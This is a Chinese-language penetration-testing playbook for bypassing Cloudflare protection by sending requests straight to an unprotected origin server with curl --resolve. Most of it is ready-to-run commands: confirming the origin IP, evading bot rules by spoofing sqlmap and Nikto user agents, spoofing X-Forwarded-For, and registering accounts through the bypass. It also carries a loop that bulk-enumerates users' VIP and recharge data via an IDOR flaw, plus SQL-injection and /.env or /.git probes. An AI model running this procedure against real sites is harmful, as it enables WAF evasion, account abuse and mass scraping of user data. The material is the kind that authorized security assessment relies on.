# Cloudflare 源站未做回源白名单 → --resolve 直连整体绕过 CF 403/WAF/bot 规则

## 适用面
目标由 Cloudflare 前置（响应带 `server: cloudflare` / `cf-ray`），但源站只做了 vhost 收口、**没做"仅允许 Cloudflare 回源"的 IP 白名单**。此时任意公网主机用 `curl --resolve <host>:443:<origin_ip>` 把域名指到源站，即可完全跳过 CF 边缘，直接与生产后端通信：CF 的 403 整体封锁、managed/bot UA 规则、速率限制全部失效，可作为后续注入探测、凭据强度验证、IDOR 批量枚举的承载通道。

## 前置条件
- 已定位疑似源站 IP：证书透明度日志（crt.sh / FOFA `cert="<域>"`）、DNS 历史、邮件头 Received、子域解析；
- 零凭据；
- 验证机能直连公网 443；
- `curl` 支持 `--resolve`（≥7.50），**必须 `--noproxy '*'`**。

> 铁律：全程 `curl -sk --noproxy '*'`。走系统代理或平台 mitm 代理会改写 TLS/源 IP（该族常见 `unexpected_eof` 或 403），得到整串假阴性。

## ① 源站确权（三条独立证据，缺一不可）
```bash
H=<对外子域>; IP=<源站IP>
# a. 直连返回与线上一致的生产内容，且 remote_ip 就是源站
curl -sk --noproxy '*' --resolve $H:443:$IP \
  -o origin_direct.html -w 'HTTP=%{http_code} SIZE=%{size_download} IP=%{remote_ip}\n' "https://$H/"
# 对照：同 URL 不加 --resolve，落到 CF 边缘
curl -sk --noproxy '*' -D- -o /dev/null "https://$H/" | grep -iE '^(server|cf-ray)'

# b. 源站证书是客户域名证书（决定性：不是 CF 边缘证书）
echo | openssl s_client -connect $IP:443 -servername $H 2>/dev/null \
  | openssl x509 -noout -subject -issuer -ext subjectAltName
#   期望 subject=CN=*.<域>  issuer=Amazon RSA 2048 M01 / DigiCert / Let's Encrypt
#   若出现 "CloudFlare Origin CA"，说明打到的是 CF 回源节点而非客户自有源站，换候选 IP

# c. 云厂商归属
getent hosts $IP     # econtrol channel-x-x-x-x.compute-1.amazonaws.com 之类
#   或 RDAP / ARIN 反查网段
```
补充确权：`naabu -host $IP -top-ports 1000` 看端口面（本族常见仅 80/443）；对同一 IP 逐个 SNI/Host 试真实 vhost（12 个候选里通常只有 www / api / 业务子域有内容）。

## ② 阴阳对照（唯一变量 = 是否经 CF）
必须同 URL、同 body、同时刻，两个请求都留着产物：
```bash
curl -sk --noproxy '*' -o /dev/null -w 'CF=%{http_code} %{size_download}\n' \
  "https://$H/api/v1/system/platform-config"                     # 期望 403 4559B「Attention Required! | Cloudflare」
curl -sk --noproxy '*' --resolve $H:443:$IP -o /dev/null -w 'ORIGIN=%{http_code}\n' \
  "https://$H/api/v1/system/platform-config"                     # 期望 200 + 后端真实 JSON 信封
```
判据：源站侧返回的是**后端业务 JSON**（`{"success":true,...}` / `{"status":"Not Found"}` / 401 鉴权错误），而不是 CF 错误页——这才叫打到应用。

## ③ 业务侧落地验证（别只报"能直连"）
拿一个真实有副作用的请求走通，证明绕过通道能驱动业务：
```bash
B='{"email":"probe+<rand>@example.com","password":"<REDACTED>","signupType":"normal"}'
# 经 CF
curl -sk --noproxy '*' -H 'Content-Type: application/json' -X POST -d "$B" \
  -w 'CF=%{http_code}\n' "https://$H/api/v1/user/signup"                   # 期望 403
# 直连源站
curl -sk --noproxy '*' --resolve $H:443:$IP \
  -H 'Content-Type: application/json' -H 'X-Forwarded-For: 203.0.113.10' \
  -X POST -d "$B" -w 'ORIGIN=%{http_code} SIZE=%{size_download}\n' \
  "https://$H/api/v1/user/signup"                                          # 期望 200 + accessToken/sessionId
TOK='<data.accessToken>'
curl -sk --noproxy '*' --resolve $H:443:$IP -H "Authorization: Bearer $TOK" \
  -w 'HTTP=%{http_code} SIZE=%{size_download}\n' "https://$H/api/v1/user/user-detail"
#   期望 200 + 完整账户画像（id/email/emailVerified/userDetails/wallets）
```
说明：`X-Forwarded-For` 只在目标另有 IP 风控、且该风控信任 XFF 时才需要（此时它本身是独立漏洞，别混为一谈）；纯回源绕过不需要它。

## ④ WAF / bot 规则失效差分（UA 是唯一变量）
```bash
UA_SQL='sqlmap/1.7.2#stable (http://sqlmap.org)'
curl -sk --noproxy '*' -A "$UA_SQL" -H "Origin: https://www.<域>" -H "Referer: https://www.<域>/" \
  -o /dev/null -w 'CF=%{http_code}\n' "https://$H/api/v1/system/platform-config"      # 期望 403
curl -sk --noproxy '*' -A "$UA_SQL" --resolve $H:443:$IP \
  -o /dev/null -w 'ORIGIN=%{http_code}\n' "https://$H/api/v1/system/platform-config"  # 期望 200
# 同法复测 UA=Nikto/2.5.0
```
注意：`nuclei` / `Acunetix-Aspect` / `WPScan` 这类 UA 常被 CF 放行，**不能拿来当绕过证据**；只有 CF 拦、源站放行的 UA 组合才算 bot 规则失效。

## ⑤ 数据放大（把既有 IDOR/枚举搬到源站通道）
```bash
for id in <id1> <id2> ...; do
  curl -sk --noproxy '*' --resolve gamification.<域>:443:$IP \
    -w "userId=$id HTTP=%{http_code} SIZE=%{size_download}\n" -o /dev/null \
    "https://gamification.<域>/api/v1/user/vip/info/?userId=$id"
done
```
零 Authorization 即可读到 VIP 档位/返水比例/月充值区间/nextTier；14/14 全 200 才说明可无限量批量枚举（这也把"个案 IDOR"升级成"批量画像抓取"）。

## 阴性结论与边界（必做，防夸大）
- **vhost 收口仍在**：随机 Host（`random-nonexistent-12345.test` / `internal.<域>` / `localhost` / `127.0.0.1`）→ `awselb 404 / 0B`。所以只能说"能打该 IP 上的既有生产 vhost"，不能说"能横向到其它客户 vhost"。
- **无限速未证明**：单端点 40 次全 200 属单点观察，不外推。
- **不是注入**：`?userId=` 传 `1'` / `AND 1=1` / `AND 1=2` / `1::int` / `;SELECT pg_sleep(5)--` 六组响应全 200、长度逐字一致、耗时无差异 ⇒ 参数强类型化。别误报 SQLi。
- **源站不必然暴露调试面**：`/actuator*`、`/swagger*`、`/api-docs`、`/metrics`、`/health`、`/.env`、`/.git/config`、`/robots.txt` 在 API 侧统一 404（`{"status":"Not Found"}` 22B），在 SPA 侧是统一整页 404。别把"能直连"直接升级成 RCE/后台权限。
- **端口面**：naabu top-1000 仅 80/443（8080/8443/9200/6379/27017 全关）——没打穿就如实写。

## 证伪条件（拿这套打法时先验证这四条）
1. `--resolve` 拿不到目标内容 或 证书不是目标域名 → "活源站"不成立（换候选 IP）；
2. 源站对所有非 CF 来源返回 403/连接重置 → 已补回源白名单，绕过不成立；
3. CF 403 只是地域性，源站同样 403 → 绕过无价值；
4. 打到的 vhost 返 `awselb 404 / 0B` → Host/SNI 不对，不是目标 vhost。

## 实例记录（可作判据模板）
- 源站：AWS us-east-1 `econtrol channel-<ip 段>.compute-1.amazonaws.com`，仅 80/443；
- 源站证书：`CN=*.<域>`，issuer `Amazon RSA 2048 M01`（非 CF 证书）；
- 存活 vhost：仅 3 个（www / api / 业务子域）；主域裸名 → 308 跳 www；
- 阴阳对照：无 Origin/Referer 时 CF `403/4559B`，源站 `200` 真实信封；
- 落地证据：源站 signup `200/2143B` + JWT，user-detail `200/11539B`；
- UA 差分：`sqlmap/1.7.2`、`Nikto/2.5.0` → CF 403 / 源站 200。